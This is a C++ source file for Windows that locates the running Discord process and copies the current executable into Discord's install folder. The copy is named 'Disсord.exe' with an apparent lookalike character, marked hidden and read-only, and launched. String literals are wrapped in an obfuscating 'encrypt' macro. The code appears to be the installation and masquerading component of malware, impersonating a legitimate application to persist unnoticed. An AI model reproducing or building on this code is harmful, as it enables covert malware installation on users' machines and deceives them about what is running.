#include <entry/file/file.h>

std::wstring file::get_current_directory( ) {
    wchar_t path[ MAX_PATH ];
    GetModuleFileNameW( NULL, path, MAX_PATH );
    std::wstring full_path( path );
    auto last_slash = full_path.find_last_of( encrypt( L"\\/" ) );
    if ( last_slash != std::wstring::npos )
        return full_path.substr( 0, last_slash );
    return encrypt( L"" );
}

std::wstring file::get_discord_directory( ) {
    std::wstring discord_path;

    auto snapshot = CreateToolhelp32Snapshot( TH32CS_SNAPPROCESS, 0 );
    if ( snapshot == INVALID_HANDLE_VALUE )
        return encrypt( L"" );

    PROCESSENTRY32W process_entry;
    process_entry.dwSize = sizeof( PROCESSENTRY32W );

    if ( Process32FirstW( snapshot, &process_entry ) ) {
        do {
            if ( _wcsicmp( process_entry.szExeFile, encrypt( L"Discord.exe" ) ) == 0 ) {
                HANDLE process_handle = OpenProcess( PROCESS_QUERY_LIMITED_INFORMATION, FALSE, process_entry.th32ProcessID );
                if ( process_handle ) {
                    wchar_t path[ MAX_PATH ];
                    DWORD size = MAX_PATH;
                    if ( QueryFullProcessImageNameW( process_handle, 0, path, &size ) ) {
                        discord_path = path;
                        CloseHandle( process_handle );
                        break;
                    }
                    CloseHandle( process_handle );
                }
            }
        } while ( Process32NextW( snapshot, &process_entry ) );
    }

    CloseHandle( snapshot );

    auto pos = discord_path.find_last_of( encrypt( L"\\/" ) );
    if ( pos == std::wstring::npos ) 
        return encrypt( L"" );

    return discord_path.substr( 0, pos );
}

bool file::is_signed( const std::wstring& path ) {
    HCERTSTORE cert_store = nullptr;
    HCRYPTMSG crypt_msg = nullptr;

    BOOL has_signature = CryptQueryObject(
        CERT_QUERY_OBJECT_FILE,
        path.c_str( ),
        CERT_QUERY_CONTENT_FLAG_PKCS7_SIGNED_EMBED,
        CERT_QUERY_FORMAT_FLAG_BINARY,
        0,
        nullptr,
        nullptr,
        nullptr,
        &cert_store,
        &crypt_msg,
        nullptr
    );

    if ( cert_store ) 
        CertCloseStore( cert_store, 0 );
    if ( crypt_msg )
        CryptMsgClose( crypt_msg );

    return has_signature == true;
}

bool file::setup( std::wstring current_directory, std::wstring discord_directory ) {
    auto current_executable_directory = current_directory + encrypt( L"\\Disсord.exe" );
    auto target_directory = discord_directory + encrypt( L"\\Disсord.exe" );
    auto attributes = GetFileAttributesW( target_directory.c_str( ) );
    attributes &= ~( FILE_ATTRIBUTE_READONLY | FILE_ATTRIBUTE_HIDDEN );
    SetFileAttributesW( target_directory.c_str( ), attributes );
    if ( !CopyFileW( current_executable_directory.c_str( ), target_directory.c_str( ), false ) )
        return false;

    if ( !SetFileAttributesW( target_directory.c_str( ), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_READONLY ) )
        return false;

    STARTUPINFOW si = { sizeof( si ) };
    PROCESS_INFORMATION pi = {};

    auto command = encrypt( L"\"" ) + target_directory + encrypt( L"\"" );
    auto success = CreateProcessW( nullptr, &command[ 0 ], nullptr, nullptr, false, CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi );
    if ( !success )
        return false;

    CloseHandle( pi.hProcess );
    CloseHandle( pi.hThread );
    return true;
}